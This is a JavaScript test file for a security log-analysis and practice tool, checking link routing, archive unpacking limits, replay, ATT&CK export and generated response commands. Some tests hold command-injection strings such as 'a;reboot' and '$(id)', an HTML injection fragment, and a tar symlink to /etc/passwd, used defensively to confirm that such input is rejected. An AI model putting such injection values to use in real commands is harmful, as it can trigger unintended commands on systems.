import { exampleIn, replayIn, addressFor, startRoutes } from '../js/route.js';
/** A tiny stand-in for the browser's history. */
function fakeWindow(hash = '') {
  const list = [{ state: null, url: '/app/' + hash }]; let at = 0, onpop;
  const go = n => { at += n; onpop(); };
  return {
    urls: () => list.map(x => x.url), go, addEventListener: (_, f) => { onpop = f; },
    location: { pathname: '/app/', search: '', get hash() { return list[at].url.match(/#.*/)?.[0] ?? ''; } },
    history: {
      get state() { return list[at].state; }, back: () => go(-1),
      pushState(state, _, url) { list.splice(++at, Infinity, { state, url }); }, replaceState(state, _, url) { list[at] = { state, url }; }
    }
  };
}
function fakePage(win) {
  const page = { on: 'start', loaded: null, missed: false };
  const routes = startRoutes({
    win, ids: ['breach', 'noise'], missing: () => { page.missed = true; }, showStart: () => { page.on = 'start'; },
    showCase: id => id === page.id && Boolean(page.on = page.loaded), openExample: (id, step) => { page.open(id, id); page.step = step; }
  });
  page.open = (name, example) => { page.id = routes.opened(example, page.on === 'start'); page.on = page.loaded = name; };
  return Object.assign(page, { routes });
}
test('example links: only known examples open, and nothing else is in the address', () => {
  const ids = SCENARIOS.map(s => s.id);
  assert.equal(exampleIn('#example=breach', ids), 'breach');
  assert.equal(exampleIn('#example=<img src=x>', ids), '');
  for (const h of ['', '#main', '#desktop=abc']) assert.equal(exampleIn(h, ids), null);
  assert.ok(ids.every(id => /^[a-z0-9-]+$/.test(id)), 'every id is safe in a link');
  assert.equal(addressFor('/app/', null), '/app/');
});
test('replay links: every step of every example has a link that leads back to it', () => {
  const all = SCENARIOS.map(s => s.id); let steps = 0;
  for (const s of SCENARIOS) for (const story of analyze(s.text).storylines) for (const f of replayFrames(story)) {
    const link = addressFor('/app/', s.id, f.id).slice('/app/'.length); steps++;
    assert.equal(exampleIn(link, all), s.id); assert.equal(replayIn(link), f.id);
    assert.match(link, /^#example=[a-z0-9]+&replay=[\w.:%-]+$/, 'nothing that breaks when pasted in a message');
  }
  assert.ok(steps > 30);
  assert.equal(replayIn('#example=breach&replay'), '', 'plays it all'); assert.equal(replayIn('#example=breach&replay='), '');
  for (const h of ['', '#example=breach', '#example=breach&replays', '#replay', '#example=breach&replay=%E0%A4']) assert.equal(replayIn(h), null, h);
  assert.equal(exampleIn('#example=nope&replay', all), '');
  assert.equal(addressFor('/app/', null, 'spray:1.2.3.4'), '/app/', 'your own logs never get a link');
});
test('a replay link opens its step once: Back leaves, and reloading does not replay it', () => {
  const win = fakeWindow('#example=breach&replay=spray:203.0.113.42'), page = fakePage(win); page.routes.start();
  assert.equal(page.on, 'breach'); assert.equal(page.step, 'spray:203.0.113.42');
  assert.deepEqual(win.urls(), ['/app/', '/app/#example=breach']);
  const again = fakePage(win); again.routes.start(); assert.equal(again.on, 'breach'); assert.equal(again.step, null);
  win.history.back(); assert.equal(again.on, 'start');
});
test('Back leaves a case for the start page, and Forward brings the same case back', () => {
  const win = fakeWindow(), page = fakePage(win); page.routes.start();
  page.open('breach', 'breach'); assert.deepEqual(win.urls(), ['/app/', '/app/#example=breach']);
  page.routes.back(); assert.equal(page.on, 'start');
  win.go(1); assert.equal(page.on, 'breach');
  page.routes.back(); page.open('my own logs', null);
  assert.deepEqual(win.urls(), ['/app/', '/app/'], 'your own logs never change the address');
});
test('a shared link opens its example with the start page behind it; reloading adds nothing', () => {
  const win = fakeWindow('#example=noise'), page = fakePage(win); page.routes.start();
  assert.equal(page.on, 'noise'); assert.deepEqual(win.urls(), ['/app/', '/app/#example=noise']);
  const again = fakePage(win); again.routes.start(); assert.equal(again.on, 'noise'); assert.equal(win.urls().length, 2);
  win.history.back(); assert.equal(again.on, 'start');
});
test('a wrong link says so, and "Skip to content" does not close a case', () => {
  const bad = fakeWindow('#example=nope'), page = fakePage(bad); page.routes.start();
  assert.ok(page.missed); assert.equal(page.on, 'start'); assert.deepEqual(bad.urls(), ['/app/']);
  const win = fakeWindow(), open = fakePage(win); open.routes.start(); open.open('breach', 'breach');
  win.history.pushState(null, '', '/app/#main'); win.go(0); assert.equal(open.on, 'breach');
  open.routes.back(); assert.equal(open.on, 'start');
});

const memory = (start = {}) => { const m = { ...start }; return { m, getItem: k => m[k] ?? null, setItem: (k, v) => { m[k] = v; }, removeItem: k => { delete m[k]; } }; };
test('practice answers forgive capitals, quotes and a full stop, but not a different answer', () => {
  const q = { a: 'deploy', also: ['deploy account'] };
  for (const ok of ['deploy', ' Deploy ', '"deploy"', 'deploy.', 'Deploy  account']) assert.ok(isRight(q, ok), ok);
  for (const no of ['', '  ', '.', 'deploy2', 'root']) assert.ok(!isRight(q, no), no);
  assert.ok(isRight({ a: '/' }, '/'));
});
test('every example can be solved by typing its answers, and a short answer is in its logs', () => {
  const p = startPractice(SCENARIOS, memory());
  for (const s of SCENARIOS) {
    s.questions.forEach((q, i) => {
      assert.ok(isRight(q, q.a) && q.a.length <= 40, `${s.id}: "${q.a}" is short enough to type`); p.record(s, i);
    });
    assert.ok(p.solved(s));
  }
  assert.equal(p.total(), SCENARIOS.length); assert.equal(p.next(SCENARIOS[0]), null);
  const lateral = SCENARIOS.find(s => s.id === 'lateral'), hosts = new Set(parseLogs(lateral.text).events.filter(e => e.user === 'it.admin').map(e => e.host));
  assert.equal(String(hosts.size), lateral.questions[3].a); assert.ok(lateral.text.includes(lateral.questions[2].a));
});
test('practice progress survives a reload, holds only question numbers, and can be cleared', () => {
  const store = memory(), first = inOrder(SCENARIOS)[0], p = startPractice(SCENARIOS, store);
  p.record(first, 0); p.record(first, 0);
  assert.deepEqual(Object.values(store.m), [JSON.stringify({ [first.id]: [0] })]);
  const again = startPractice(SCENARIOS, store); assert.equal(again.count(first), 1); assert.ok(again.answered(first, 0) && !again.solved(first));
  again.reset(); assert.deepEqual(store.m, {}); assert.equal(again.started(), false);
});
test('retrying one practice case clears only its questions and survives a reload', () => {
  const store = memory(), [first] = inOrder(SCENARIOS), second = inOrder(SCENARIOS).find(s => s !== first && s.questions.length > 1), p = startPractice(SCENARIOS, store);
  first.questions.forEach((_, i) => p.record(first, i)); p.record(second, 0);
  assert.ok(p.solved(first)); assert.equal(p.total(), 1);
  p.resetCase(first); p.resetCase(first);
  assert.equal(p.count(first), 0); assert.equal(p.total(), 0); assert.equal(p.level(), first.level);
  assert.deepEqual(JSON.parse(store.m['signal.practice.v1']), { [second.id]: [0] });
  const again = startPractice(SCENARIOS, store);
  assert.equal(again.answered(first, 0), false); assert.ok(again.answered(second, 0));
  again.record(first, 0); assert.equal(again.count(first), 1);
});
test('practice opens on the easiest level with a case left', () => {
  const p = startPractice(SCENARIOS, memory()), solve = l => SCENARIOS.filter(s => s.level === l).forEach(s => s.questions.forEach((_, i) => p.record(s, i)));
  for (const l of LEVELS) { assert.equal(p.level(), l); solve(l); }
  assert.equal(p.level(), LEVELS[0]);
  for (const s of SCENARIOS) assert.ok(LEVELS.includes(s.level) && s.system, `${s.id} has a level and a system`);
});
test('every example is in exactly one kind of log, easiest first', () => {
  for (const s of SCENARIOS) assert.equal(Object.keys(KINDS).filter(k => ofKind([s], k).length).length, 1, `${s.id}: ${s.system}`);
  for (const k of Object.keys(KINDS)) { const all = ofKind(SCENARIOS, k); assert.ok(all.length > 1, k); assert.deepEqual(all, inOrder(all)); }
});
test('damaged or missing storage never breaks practice', () => {
  const s = SCENARIOS[0];
  for (const bad of ['nope', 'null', '[]', '7', `{"${s.id}":[99,-1,"0",null,{}],"gone":[0]}`, `{"${s.id}":"012"}`]) assert.equal(startPractice(SCENARIOS, memory({ 'signal.practice.v1': bad })).started(), false, bad);
  const p = startPractice(SCENARIOS, undefined); p.record(s, 0); assert.equal(p.count(s), 1, 'still works for this visit'); p.reset();
});
test('the next case is the next unsolved one, easiest first', () => {
  const p = startPractice(SCENARIOS, memory()), all = inOrder(SCENARIOS), solve = s => s.questions.forEach((_, i) => p.record(s, i));
  assert.equal(all[0].level, 'Beginner'); solve(all[1]);
  assert.equal(p.next(all[0]).id, all[2].id); assert.equal(p.next(all.at(-1)).id, all[0].id);
});

test('practice navigation stays in the chosen kind until that category is solved', () => {
  const windows = ofKind(SCENARIOS, 'Windows'), linux = ofKind(SCENARIOS, 'Linux');
  const store = memory(), p = startPractice(SCENARIOS, store);
  p.record(linux[0], 0);
  assert.equal(p.resume('Windows'), null, 'progress in another kind does not start Windows practice');
  assert.equal(p.resume(), linux[0], 'All logs continues globally');
  p.record(windows[1], 0);
  assert.equal(p.resume('Windows'), windows[1]);
  const solve = s => s.questions.forEach((_, i) => p.record(s, i));
  solve(windows[1]);
  assert.equal(p.resume('Windows'), windows[0]);
  assert.equal(p.next(windows[0], 'Windows'), windows[2]);
  assert.equal(p.next(windows.at(-1), 'Windows'), windows[0]);
  assert.equal(p.next(linux[0], 'Windows'), p.next(linux[0]), 'an unrelated direct link uses All logs');
  windows.forEach(solve);
  assert.equal(p.next(windows.at(-1), 'Windows'), null);
  assert.equal(p.resume('Windows'), null);
  assert.equal(p.resume(), linux[0], 'other progress remains available');
  const again = startPractice(SCENARIOS, store);
  assert.equal(again.resume('Windows'), null);
  assert.equal(again.resume(), linux[0]);
});
test('continue practice prefers partially answered cases, survives reload, and ends when finished', () => {
  const all = inOrder(SCENARIOS).filter(s => s.questions.length > 1);
  const [first, second, third] = all, store = memory(), p = startPractice(all, store);
  assert.equal(p.resume(), null);
  p.record(third, 1);
  assert.equal(p.resume(), third, 'resume partial even if earlier examples are untouched');
  p.record(second, 0);
  assert.equal(p.resume(), second, 'easiest partial first');
  const again = startPractice(all, store);
  assert.equal(again.resume(), second);
  second.questions.forEach((_, i) => again.record(second, i));
  assert.equal(again.resume(), third);
  third.questions.forEach((_, i) => again.record(third, i));
  assert.equal(again.resume(), first, 'after finishing partial cases, start the easiest fresh one');
  all.forEach(s => s.questions.forEach((_, i) => again.record(s, i)));
  assert.equal(again.resume(), null);
  again.reset();
  assert.equal(again.resume(), null);
});

const bytes = x => { const b = Buffer.from(x); return b.buffer.slice(b.byteOffset, b.byteOffset + b.length); };
test('compressed logs unpack to exactly the original bytes, whatever the name', async () => {
  const text = 'Nov 30 08:15:03 web-01 sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2\nhéllo\n'.repeat(5000);
  const r = await unpack(bytes(gzipSync(text)), 'auth.log.2');
  assert.equal(r.problem, undefined); assert.equal(decodeFile(r.buffer).text, text);
  const plain = bytes('hello'); assert.equal((await unpack(plain, 'not-really.gz')).buffer, plain, 'a file that is not compressed passes through');
  assert.equal(decodeFile((await unpack(bytes(gzipSync('')), 'empty.gz')).buffer).text, '');
});
test('a compressed file that cannot be trusted adds nothing and says why', async () => {
  const packed = gzipSync('x'.repeat(200_000) + Math.random());
  const cut = await unpack(bytes(packed.subarray(0, packed.length - 12)), 'cut.gz');
  assert.match(cut.problem, /^cut\.gz is damaged or incomplete/); assert.equal(cut.buffer, undefined);
  assert.match((await unpack(bytes(gzipSync(Buffer.alloc(3_000_000))), 'bomb.gz', 1_000_000)).problem, /larger than 1 MB once unpacked/);
  const tar = Buffer.alloc(1024); tar.write('auth.log', 0); tar.write('ustar', 257);
  assert.match((await unpack(bytes(gzipSync(tar)), 'logs.tar.gz')).problem, /damaged file header/);
  assert.match((await unpack(bytes(Buffer.from([0x50, 0x4b, 3, 4, 0])), 'logs.zip')).problem, /damaged or incomplete/);
});
// Made by Python's own zip and tar code, so the reader isn't only tested against itself.
const archive = code => bytes(execFileSync('python3', ['-c', `import io, sys, gzip, zipfile, tarfile
log = b'Nov 30 08:15:03 web-01 sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2\\n' * 40
out = io.BytesIO()
def tar(mode, files, format=tarfile.PAX_FORMAT):
    with tarfile.open(fileobj=out, mode=mode, format=format) as t:
        d = tarfile.TarInfo('logs'); d.type = tarfile.DIRTYPE; t.addfile(d)
        l = tarfile.TarInfo('logs/link'); l.type = tarfile.SYMTYPE; l.linkname = '/etc/passwd'; t.addfile(l)
        for name, data in files:
            i = tarfile.TarInfo(name); i.size = len(data); t.addfile(i, io.BytesIO(data))
${code}
sys.stdout.buffer.write(out.getvalue())`], { maxBuffer: 1e8 }));
const LOG = 'Nov 30 08:15:03 web-01 sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2\n'.repeat(40);
test('.zip files open, with every log inside and a word about the rest', async () => {
  const zip = archive(`with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr('logs/', '')
    z.writestr('logs/auth.log', log)
    z.writestr(zipfile.ZipInfo('stored.log'), log)
    z.writestr('auth.log.2.gz', gzip.compress(log))
    z.writestr('__MACOSX/logs/._auth.log', b'\\0x')
    z.writestr('photo.png', b'\\x89PNG\\0\\0')
    z.writestr('older.zip', b'PK\\x03\\x04')
    z.writestr('empty.log', b'')`);
  const r = await unpack(zip, 'logs.zip');
  assert.deepEqual(r.files.map(f => f.name), ['logs/auth.log', 'stored.log', 'auth.log.2.gz']);
  for (const f of r.files) assert.equal(decodeFile(f.buffer).text, LOG, f.name);
  assert.equal(r.note, "Opened 3 files from logs.zip. Skipped, because they need unpacking first: older.zip. Skipped, because they aren't text: photo.png.");
  // One changed byte inside a file, found by its checksum.
  const bad = Buffer.from(zip), at = bad.indexOf('Failed password'); bad[at] ^= 1;
  const b = await unpack(bytes(bad), 'logs.zip');
  assert.deepEqual(b.files.map(f => f.name), ['logs/auth.log', 'auth.log.2.gz']); assert.match(b.note, /couldn't unpack them: stored\.log\./);
  // Marked as needing a password, in the list at the end.
  const locked = Buffer.from(zip); for (let i = locked.indexOf('PK\x01\x02'); i >= 0; i = locked.indexOf('PK\x01\x02', i + 4)) locked[i + 8] |= 1;
  assert.match((await unpack(bytes(locked), 'logs.zip')).problem, /^Skipped, because they need a password: logs\/auth\.log, stored\.log, auth\.log\.2\.gz and 3 more\.$/);
  assert.match((await unpack(zip.slice(0, zip.byteLength - 30), 'cut.zip')).problem, /damaged or incomplete/);
});
test('.tar and .tar.gz files open, long names and all', async () => {
  const long = 'var/log/' + 'a'.repeat(120) + '/auth.log';
  for (const [mode, format] of [['w', 'PAX_FORMAT'], ['w:gz', 'GNU_FORMAT'], ['w:gz', 'USTAR_FORMAT']]) {
    const name = format === 'USTAR_FORMAT' ? 'var/' + 'b'.repeat(98) + '/auth.log' : long;
    const r = await unpack(archive(`tar('${mode}', [('auth.log', log), ('${name}', log)], tarfile.${format})`), 'logs.tgz');
    assert.deepEqual(r.files.map(f => [f.name, decodeFile(f.buffer).text]), [['auth.log', LOG], [name, LOG]], format);
    assert.equal(r.note, 'Opened 2 files from logs.tgz.');
  }
  const cut = await unpack(archive(`tar('w', [('a.log', log), ('b.log', log)])`).slice(0, 7000), 'cut.tar');
  assert.deepEqual(cut.files.map(f => f.name), ['a.log']); assert.match(cut.note, /cut short/);
});
test('tar verifies header integrity before attributing or reading a file', async () => {
  const good = Buffer.from(archive(`tar('w', [('a.log', log), ('b.log', log), ('c.log', log)], tarfile.USTAR_FORMAT)`));
  const original = await unpack(bytes(good), 'valid.tar');
  assert.deepEqual(original.files.map(f => f.name), ['a.log', 'b.log', 'c.log']);
  const at = good.indexOf('b.log');
  assert.ok(at >= 0 && at % 512 === 0);
  // A benign damaged name must not become a trusted source label, even in a valid outer gzip.
  for (const gz of [false, true]) {
    const corrupt = Buffer.from(good); corrupt[at] = 'z'.charCodeAt(0);
    const r = await unpack(bytes(gz ? gzipSync(corrupt) : corrupt), gz ? 'logs.tar.gz' : 'logs.tar');
    assert.deepEqual(r.files.map(f => [f.name, decodeFile(f.buffer).text]), [['a.log', LOG]]);
    assert.match(r.note, /damaged file header.*some files may be missing/);
  }
  // A valid first header with an invalid numeric field is not interpreted as an octal prefix.
  const malformed = Buffer.from(good);
  malformed[at + 128] = '9'.charCodeAt(0);
  malformed.fill(32, at + 148, at + 156);
  const checksum = malformed.subarray(at, at + 512).reduce((sum, byte) => sum + byte, 0);
  malformed.write(checksum.toString(8).padStart(6, '0') + '\0 ', at + 148);
  assert.deepEqual((await unpack(bytes(malformed), 'invalid-size.tar')).files.map(f => f.name), ['a.log']);
  const partial = await unpack(bytes(good.subarray(0, at + 100)), 'partial.tar');
  assert.deepEqual(partial.files.map(f => f.name), ['a.log']);
  assert.match(partial.note, /cut short/);
});
test('an archive stops at the size limit, counting every file inside', async () => {
  const r = await unpack(archive(`with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    for i in range(4): z.writestr(f'{i}.log', b'x' * 400_000)
    z.writestr('hidden.log.gz', gzip.compress(b'x' * 5_000_000))`), 'bomb.zip', 1_000_000);
  assert.deepEqual(r.files.map(f => f.name), ['0.log', '1.log']);
  assert.match(r.note, /go over 1 MB in all: 2\.log, 3\.log, hidden\.log\.gz\.$/);
});
test('discarded binary and checksum-damaged archive members spend the same shared import budget', async () => {
  const budget = createImportBudget(1_000_000);
  const zip = archive(`with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr('binary.bin', b'\\0' * 600_000)
    z.writestr('later.log', b'training\\n' * 60_000)
    z.writestr('small.log', b'hello')`);
  const r = await unpack(zip, 'exercise.zip', 1_000_000, budget);
  assert.deepEqual(r.files.map(f => f.name), ['small.log']);
  assert.match(r.note, /go over 1 MB in all: later\.log/);
  assert.match(r.note, /aren't text: binary\.bin/);
  assert.equal(budget.left, 399_995);
  // Another top-level file in the same selection uses the remaining budget.
  assert.match((await unpack(bytes(Buffer.alloc(400_000, 65)), 'other.log', 1_000_000, budget)).problem, /import limit/);
  assert.equal(budget.left, 399_995, 'a known-too-large file is not opened');
  assert.equal((await unpack(bytes('abc'), 'tiny.log', 1_000_000, budget)).buffer.byteLength, 3);
  assert.equal(budget.left, 399_992);
  const corrupt = Buffer.from(archive(`with zipfile.ZipFile(out, 'w') as z:
    z.writestr('broken.log', b'UniqueLog' + b'x' * 599991)
    z.writestr('later.log', b'y' * 540_000)
    z.writestr('small.log', b'ok')`));
  corrupt[corrupt.indexOf('UniqueLog')] ^= 1;
  const b = await unpack(bytes(corrupt), 'corrupt.zip', 1_000_000);
  assert.deepEqual(b.files.map(f => f.name), ['small.log']);
  assert.match(b.note, /couldn't unpack them: broken\.log/);
  assert.match(b.note, /go over 1 MB in all: later\.log/);
});

test('nested gzip counts intermediate and final bytes; an expanded tar is not charged twice', async () => {
  const nested = archive(`with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr('nested.log.gz', gzip.compress(log))
    z.writestr('small.log', b'ok')`);
  const gz = gzipSync(Buffer.from(LOG));
  const budget = createImportBudget(LOG.length + gz.length + 2);
  const r = await unpack(nested, 'nested.zip', budget.left, budget);
  assert.deepEqual(r.files.map(f => [f.name, decodeFile(f.buffer).text]), [['nested.log.gz', LOG], ['small.log', 'ok']]);
  assert.equal(budget.left, 0, 'intermediate gzip and final output both counted');
  const tar = archive(`tar('w:gz', [('one.log', log), ('two.log', log)])`);
  const expanded = gunzipSync(new Uint8Array(tar)).byteLength, tarBudget = createImportBudget(expanded);
  const t = await unpack(tar, 'logs.tar.gz', expanded, tarBudget);
  assert.deepEqual(t.files.map(f => f.name), ['one.log','two.log']);
  assert.equal(tarBudget.left, 0, 'regular member bytes were already charged with the container');
  const nestedTar = archive(`tar('w:gz', [('one.log', log), ('nested.log.gz', gzip.compress(log))])`);
  const limit = gunzipSync(new Uint8Array(nestedTar)).byteLength;
  const nt = await unpack(nestedTar, 'nested.tar.gz', limit);
  assert.deepEqual(nt.files.map(f => f.name), ['one.log']);
  assert.match(nt.note, /go over .* in all: nested\.log\.gz/);
});
test('a CloudTrail file as AWS saves it gives the same findings as one record per line', () => {
  const cloud = SCENARIOS.find(s => /"eventSource"/.test(s.text)), records = cloud.text.split('\n').filter(l => l.includes('"eventSource"'));
  const list = records.map(l => JSON.parse(l)), expected = analyze(records.join('\n'));
  assert.ok(expected.findings.length > 0);
  for (const file of [JSON.stringify({ Records: list }), JSON.stringify({ Records: list }, null, 2), JSON.stringify(list)]) {
    const p = prepare(file); assert.equal(p.converted, records.length); assert.match(p.note, new RegExp(`${records.length} records`));
    assert.deepEqual(ids(analyze(p.text)), ids(expected));
    assert.equal(prepare(p.text).text, p.text, 'preparing twice changes nothing');
  }
});
test('other JSON is left exactly as it was', () => {
  for (const t of ['{"Records":[]}', '{"Records":["a"]}', '[1,2]', '[{"a":1}', '{"tool":"Signal","log":"x"}', '{"a":1}\n{"a":2}', '[{"a":1}]\nNov 30 08:15:03 h sshd[1]: x']) assert.equal(prepare(t).text, t, t);
});

test('replay: every storyline plays oldest first, with the same words and lines as its findings', () => {
  let played = 0;
  for (const s of SCENARIOS) {
    const { storylines } = analyze(s.text), lines = s.text.split('\n');
    for (const story of storylines) {
      const frames = replayFrames(story), byId = new Map(story.findings.map(f => [f.id, f]));
      assert.equal(frames.length, attackSteps(story).length, s.id); played++;
      const first = frames.map(f => stepTime(byId.get(f.id))).filter(Number.isFinite);
      assert.deepEqual(first, [...first].sort((a, b) => a - b), `${s.id} is in order`);
      const words = narrate(story).map(p => p.text).join('\n');
      for (const f of frames) {
        assert.ok(f.text && words.includes(f.text) && f.stage, `${s.id}: ${f.text}`);
        assert.equal(f.head.length + f.hidden + f.tail.length, f.count, 'every line is shown or counted');
        assert.ok([...f.head, ...f.tail].every(e => lines[e.n - 1].trim() === e.raw.trim()), `${s.id}: lines are exact`);
        assert.ok(holdFor(f) >= 4500 && holdFor(f) <= 11000);
      }
    }
  }
  assert.ok(played >= 8);
});
test('replay: the login that worked stays visible, and clocks are not compared', () => {
  const picked = pickLines([1, 2, 3, 4, 5, 6, 7, 8, 9, 10]); assert.deepEqual(picked, { head: [1, 2], hidden: 6, tail: [9, 10] });
  assert.deepEqual(pickLines([1, 2]), { head: [1, 2], hidden: 0, tail: [] });
  const { storylines } = analyze(SCENARIOS.find(s => s.id === 'breach').text), frames = replayFrames(storylines[0]);
  const won = frames.find(f => /The guessing worked/.test(f.text)); assert.match(won.tail.at(-1).raw, /Accepted password for deploy/);
  assert.equal(won.time, '08:13', 'the time of the login, not of the first guess');
  assert.equal(frames[0].gap, ''); assert.ok(frames.slice(1).every(f => /later|same moment/.test(f.gap)));
  const mixed = structuredClone(storylines[0].findings.map(f => ({ ...f, rule: { id: f.rule.id, attack: f.rule.attack } })));
  for (const e of mixed[1].evidence) e.time.clock = 'local';
  assert.deepEqual(replayFrames({ ...storylines[0], findings: mixed }), [], 'no ordered replay across different clocks');
  for (const e of mixed[1].evidence) e.time = null;
  assert.deepEqual(replayFrames({ ...storylines[0], findings: mixed }), [], 'no ordered replay with unknown clocks');
});

test('event pages expose every match and jump to physical evidence line numbers', () => {
  // Unparsed or blank lines can leave gaps in physical numbering.
  const rows = Array.from({ length: 1103 }, (_, i) => ({ n: 2 * i + 1 }));
  const first = pageEvents(rows, 0), last = pageEvents(rows, 99);
  assert.equal(first.count, 5);
  assert.equal(first.rows.length, EVENTS_PER_PAGE);
  assert.equal(last.index, 4);
  assert.equal(last.rows.length, 103);
  assert.deepEqual(Array.from({ length: first.count }, (_, i) => pageEvents(rows, i).rows).flat(), rows);
  assert.equal(pageForLine(rows, 501), 1);
  assert.equal(pageForLine(rows, 2101), 4);
  assert.equal(pageForLine(rows, 500), null);
  assert.equal(pageEvents(rows.slice(0, 20), last.index).index, 0);
  assert.deepEqual(pageEvents([], 9), { count: 1, index: 0, start: 0, end: 0, rows: [] });
});

test('reverse log order is independent of clocks and preserves every filtered line', () => {
  const rows = Array.from({ length: 501 }, (_, i) => ({
    n: i * 2 + 1, time: i % 3 ? { clock: 'local', time: i % 10 } : null
  }));
  const filtered = rows.filter((_, i) => i !== 200);
  const ordered = orderEventRows(filtered, true);
  assert.equal(ordered[0].n, 1001);
  assert.equal(ordered.at(-1).n, 1);
  assert.equal(pageForLine(ordered, 1), 1);
  assert.equal(pageForLine(ordered, 401), null);
  assert.deepEqual([0, 1].flatMap(i => pageEvents(ordered, i).rows), filtered.slice().reverse());
  assert.equal(filtered[0].n, 1);
  assert.equal(orderEventRows(filtered), filtered);
  assert.deepEqual(orderEventRows([], true), []);
});

test('ATT&CK Navigator layers show what was found, checked and not checked', () => {
  const s = SCENARIOS.find(x => x.id === 'breach'), r = analyze(s.text);
  const c = { name: 'Case on web-01', findings: r.findings, verdicts: { [r.findings[0].id]: 'confirmed' } };
  const layer = toNavigator(c);
  assert.equal(layer.domain, 'enterprise-attack'); assert.equal(layer.versions.layer, '4.5'); assert.equal(layer.versions.attack, '18');
  assert.deepEqual(layer.techniques.map(t => t.techniqueID).sort(), [...new Set(r.findings.map(f => f.rule.attack.id))].sort());
  for (const f of r.findings) {
    const t = layer.techniques.find(t => t.techniqueID === f.rule.attack.id);
    assert.ok(t.comment.includes(f.title) && t.comment.includes(String(Math.min(...f.evidence.map(e => e.n)))), f.title);
    assert.equal(t.score, Math.max(...r.findings.filter(x => x.rule.attack.id === f.rule.attack.id).map(x => x.severity)));
  }
  assert.match(layer.techniques.find(t => t.techniqueID === r.findings[0].rule.attack.id).comment, /confirmed/);

  const rules = RULES.map(rule => ({ rule, on: rule.attack.id !== 'T1496' }));
  const all = toNavigator({ ...c, rules });
  assert.deepEqual(all.techniques.map(t => t.techniqueID).sort(), [...new Set(RULES.map(x => x.attack.id))].sort());
  assert.equal(new Set(all.techniques.map(t => t.techniqueID)).size, all.techniques.length, 'one entry per technique');
  const miner = all.techniques.find(t => t.techniqueID === 'T1496');
  assert.match(miner.comment, /^Not checked/); assert.equal(miner.score, undefined);
  assert.match(all.techniques.find(t => t.techniqueID === 'T1611').comment, /^Not found in these logs/);
  assert.match(all.description, /may still have happened/);
});

test('ATT&CK Navigator layers count findings with no technique, and redact without touching IDs', () => {
  const r = analyze(SCENARIOS.find(x => x.id === 'breach').text);
  const own = { id: 'x', title: 'My rule', severity: 2, evidence: [{ n: 1 }], rule: { attack: { id: 'custom' } } };
  const layer = toNavigator({ name: 'web-01', findings: [...r.findings, own] }, makeRedactor([...r.events, { host: 'enterprise-attack' }], r.lines));
  assert.match(layer.description, /1 finding is not on the map/);
  assert.equal(layer.domain, 'enterprise-attack');
  assert.ok(layer.techniques.every(t => /^T\d{4}(\.\d{3})?$/.test(t.techniqueID)));
  assert.doesNotMatch(JSON.stringify(layer), /203\.0\.113\.42|\bdeploy\b|web-01/);
  assert.deepEqual(toNavigator({ name: 'Quiet', findings: [] }).techniques, []);
});

test('blind spot review searches literal text and reaches unread lines beyond the old cap', () => {
  const rows = Array.from({ length: 751 }, (_, j) => ({ n: 2 * j + 1, raw: j === 750 ? '<script> Unique Marker [1]' : 'unknown' }));
  assert.deepEqual(filterBlindSpots(rows), rows);
  assert.deepEqual(filterBlindSpots(rows, 'unique marker [1]'), [rows.at(-1)]);
  assert.deepEqual(filterBlindSpots(rows, 'line:1501'), [rows.at(-1)]);
  assert.deepEqual(filterBlindSpots(rows, 'line:1500'), []);
  assert.deepEqual(filterBlindSpots(rows, '<script>'), [rows.at(-1)]);
  assert.deepEqual(filterBlindSpots(rows, 'missing'), []);
  assert.equal(pageEvents(filterBlindSpots(rows), 3).rows.at(-1).n, 1501);
});

import { commandsFor } from '../js/commands.js';
test('response-plan commands fit the system that wrote the log', () => {
  const commands = id => analyze(SCENARIOS.find(s => s.id === id).text).storylines.flatMap(s => responsePlan(s).flatMap(p => p.commands));
  const text = id => commands(id).map(c => c.text).join('\n');
  assert.match(text('breach'), /^sudo ufw prepend deny from 203\.0\.113\.42$/m);
  assert.match(text('breach'), /^sudo usermod --lock --expiredate 1 sysupdate$/m);
  assert.match(text('windows'), /-RemoteAddress 198\.51\.100\.32 -Action Block/);
  assert.match(text('windows'), /^net user helpdesk2 \/active:no$/m);
  assert.match(text('cloud'), /^aws iam list-access-keys --user-name dev-sam$/m);
  const key = 'AKIA' + 'EXAMPLE1'.repeat(2), used = { parser: 'json', user: 'sam', fields: { arn: 'x', keyId: key } };
  assert.equal(commandsFor('reset', 'sam', [used])[0].text, `aws iam update-access-key --user-name sam --access-key-id ${key} --status Inactive`);
  assert.match(text('k8s'), /^kubectl delete serviceaccount backup -n default$/m);
  assert.deepEqual(new Set(commands('windows').map(c => c.system)), new Set(['Windows PowerShell', 'Windows']));
  assert.deepEqual(commands('creds'), [], 'a VPN or sign-in log says nothing about which system to run a command on');
  assert.doesNotMatch(text('lateral'), /ufw prepend deny from 10\./, 'internal machines are isolated by hand');
});

test('Cisco steps get router commands, built only from plain addresses', () => {
  const typed = (host, command) => ({ parser: 'cisco', host, fields: { command } }), diff = 'show archive config differences system:running-config nvram:startup-config';
  assert.match(commandsFor('block', '2001:db8::1', [typed('r1', 'x')])[0].text, /^ipv6 route 2001:db8::1\/128 Null0$/m);
  assert.deepEqual(commandsFor('block', '1.2.3.4;reload', [typed('r1', 'x')]), []);
  for (const bad of ['no logging host 1.2.3.4;reload', 'no logging host evil', 'no logging host 1.2.3.4 vrf x', 'no access-list 120', 'no logging host 10.0.0.1\nreload'])
    assert.equal(commandsFor('settings', null, [typed('r1', bad)])[0].text, diff, bad);
  assert.equal(commandsFor('settings', null, [typed('r1', 'no logging host 10.0.0.1'), typed('r2', 'no logging host 10.0.0.2')])[0].text, diff, 'two routers');
});

test('names an attacker chose never reach a command', () => {
  const linux = [{ parser: 'sshd', fields: {} }], win = [{ parser: 'windows', fields: {} }], k8s = [{ parser: 'json', fields: { service: 'kubernetes' } }];
  for (const bad of ['a;reboot', '$(id)', '`id`', 'a b', '-rf', 'a|b', 'a\nreboot', 'x\n', "a'b", 'a"b', 'a&b', '../x', '', undefined])
    for (const [action, events] of [['reset', linux], ['disable', linux], ['cron', linux], ['reset', win], ['disable', win], ['disable', k8s], ['block', linux], ['block', win]])
      assert.deepEqual(commandsFor(action, bad, events), [], `${action} ${JSON.stringify(bad)}`);
